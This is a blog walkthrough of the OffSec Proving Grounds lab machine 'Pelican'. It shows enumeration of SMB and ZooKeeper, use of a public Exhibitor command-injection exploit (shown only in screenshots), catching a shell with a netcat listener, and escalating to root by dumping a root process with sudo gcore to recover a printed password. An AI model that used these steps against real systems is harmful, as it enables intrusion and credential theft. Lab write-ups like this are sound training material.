---
layout: post
title: Offsec box Pelican
description: A walkthrough of Offsec Proving Grounds box Pelican
categories: [OSCP, Linux]
tags: [CVE, Gcore]
---

## nmap

```bash
PORT      STATE SERVICE     VERSION
22/tcp    open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 a8:e1:60:68:be:f5:8e:70:70:54:b4:27:ee:9a:7e:7f (RSA)
|   256 bb:99:9a:45:3f:35:0b:b3:49:e6:cf:11:49:87:8d:94 (ECDSA)
|_  256 f2:eb:fc:45:d7:e9:80:77:66:a3:93:53:de:00:57:9c (ED25519)
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp   open  netbios-ssn Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
631/tcp   open  ipp         CUPS 2.2
|_http-title: Forbidden - CUPS v2.2.10
| http-methods: 
|   Supported Methods: GET HEAD OPTIONS POST PUT
|_  Potentially risky methods: PUT
|_http-server-header: CUPS/2.2 IPP/2.1
2181/tcp  open  zookeeper   Zookeeper 3.4.6-1569965 (Built on 02/20/2014)
2222/tcp  open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 a8:e1:60:68:be:f5:8e:70:70:54:b4:27:ee:9a:7e:7f (RSA)
|   256 bb:99:9a:45:3f:35:0b:b3:49:e6:cf:11:49:87:8d:94 (ECDSA)
|_  256 f2:eb:fc:45:d7:e9:80:77:66:a3:93:53:de:00:57:9c (ED25519)
8080/tcp  open  http        Jetty 1.0
|_http-title: Error 404 Not Found
|_http-server-header: Jetty(1.0)
8081/tcp  open  http        nginx 1.14.2
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://192.168.172.98:8080/exhibitor/v1/ui/index.html
|_http-server-header: nginx/1.14.2
39605/tcp open  java-rmi    Java RMI
Service Info: Host: PELICAN; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_clock-skew: mean: 1h39m59s, deviation: 2h53m13s, median: -1s
| smb2-time: 
|   date: 2026-12-07T22:36:17
|_  start_date: N/A
| smb-os-discovery: 
|   OS: Windows 6.1 (Samba 4.9.5-Debian)
|   Computer name: pelican
|   NetBIOS computer name: PELICAN\x00
|   Domain name: \x00
|   FQDN: pelican
|_  System time: 2026-12-07T17:36:16-05:00
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
```

There's quite a few open ports, I will begin by looking at null auth possibilities on SMB. 

## Null auth

```bash
smbclient -L //$IP/ -U 'anonymous'
```

![pelican_null](/assets/img/pelican/pelican_null.png)

```bash
smbmap -H $IP
```

![pelican_smbmap](/assets/img/pelican/pelican_smbmap.png)

```bash
enum4linux -a $IP
```

![pelican_enum4linux](/assets/img/pelican/pelican_enum4linux.png)

![pelican_enum4linux](/assets/img/pelican/pelican_enum4linux1.png)

### checking shares

None of the above output indicates I can do anything more other than list the shares, but it never hurts to manually check.

```bash
smbclient //$IP/print$ -U 'anonymous'
smbclient //$IP/IPC$ -U 'anonymous'
```

![pelican_shares](/assets/img/pelican/pelican_shares.png)

No dice, so let's move on.

## Port 2181

This is an unusual port, so I looked into it. It looks like it's used by Apache ZooKeeper, a coordination service for distributed systems. It keeps track of which nodes are alive, stores shared configuration, and helps multiple servers stay in sync. It does this through a hierarchical key-value store.

```bash
export IP="192.168.172.98"
echo ruok | nc -vn $IP 2181
echo srvr | nc -vn $IP 2181
echo stat | nc -vn $IP 2181
```

![pelican_2181](/assets/img/pelican/pelican_2181.png)

```bash
echo envi | nc -vn $IP 2181
echo conf | nc -vn $IP 2181
echo cons | nc -vn $IP 2181
echo dump | nc -vn $IP 2181
echo wchp | nc -vn $IP 2181
echo mntr | nc -vn $IP 2181
```

![pelican_2181 1](/assets/img/pelican/pelican_2181(1).png)

![pelican_2181 2](/assets/img/pelican/pelican_2181(2).png)

![pelican_2181 3](/assets/img/pelican/pelican_2181(3).png)

This allowed me to see inside the ports, but the information isn't super interesting so I moved to the web ports.

## Http ports 8080 and 8081

### curl 8081

```bash
export URL="http://192.168.172.98:8081/"
curl -i $URL
```

![pelican_curl](/assets/img/pelican/pelican_8081_curl.png)

This shows that there's a redirect.

```
export URL="http://192.168.172.98:8080/exhibitor/v1/ui/index.html"
```

![pelican_curl](/assets/img/pelican/pelican_curl_8081_redirect.png)

### Port 8080 curl

```bash
curl -u $URL
```

![pelican_curl_8080](/assets/img/pelican/pelican_curl_8080.png)

Here I noticed that the redirect on port 8081 is actually for port 8080, so I follow it.

## Web app port 80

The app is called Exhibitor for Zookeeper.

![pelican_zookeeper](/assets/img/pelican/pelican_zookeeper.png)

Let's look for an exploit.

```bash
searchsploit zookeeper
```


![pelican_searchsploit](/assets/img/pelican/pelican_searchsploit.png)

```bash
searchsploit -x java/webapps/48654.txt
```
![pelican_zookeeper exploit](/assets/img/pelican/pelican_zookeeper_exploit.png)

This details how to take advantage of the exploit which I do below. 

![pelican_payload](/assets/img/pelican/pelican_payload.png)

![pelican_trigger payload](/assets/img/pelican/pelican_trigger_payload.png)

I run a NC listener and get the shell.

```bash
nc -lvnp 443
```

![pelican_shell](/assets/img/pelican/pelican_shell.png)

I am logged in as user charles.

## As user Charles

```bash
sudo -l
```
![pelican_sudo](/assets/img/pelican/pelican_sudo.png)

Googling this, I find that I'm able to read strings inside a running process. Let's find some processes running as root that may have passwords.

```bash
ps -ef | grep -E 'root|sshd|mysql|password'   
```

![pelican_process](/assets/img/pelican/pelican_process.png)

```bash
sudo gcore 513
strings 513.gcore
```

![pelican_read process](/assets/img/pelican/pelican_read_process.png)

![pelican_password](/assets/img/pelican/pelican_password.png)

Hello my root password.

```bash
su root
```

Use password __ClogKingpinInning731__

![pelican_root](/assets/img/pelican/pelican_root.png)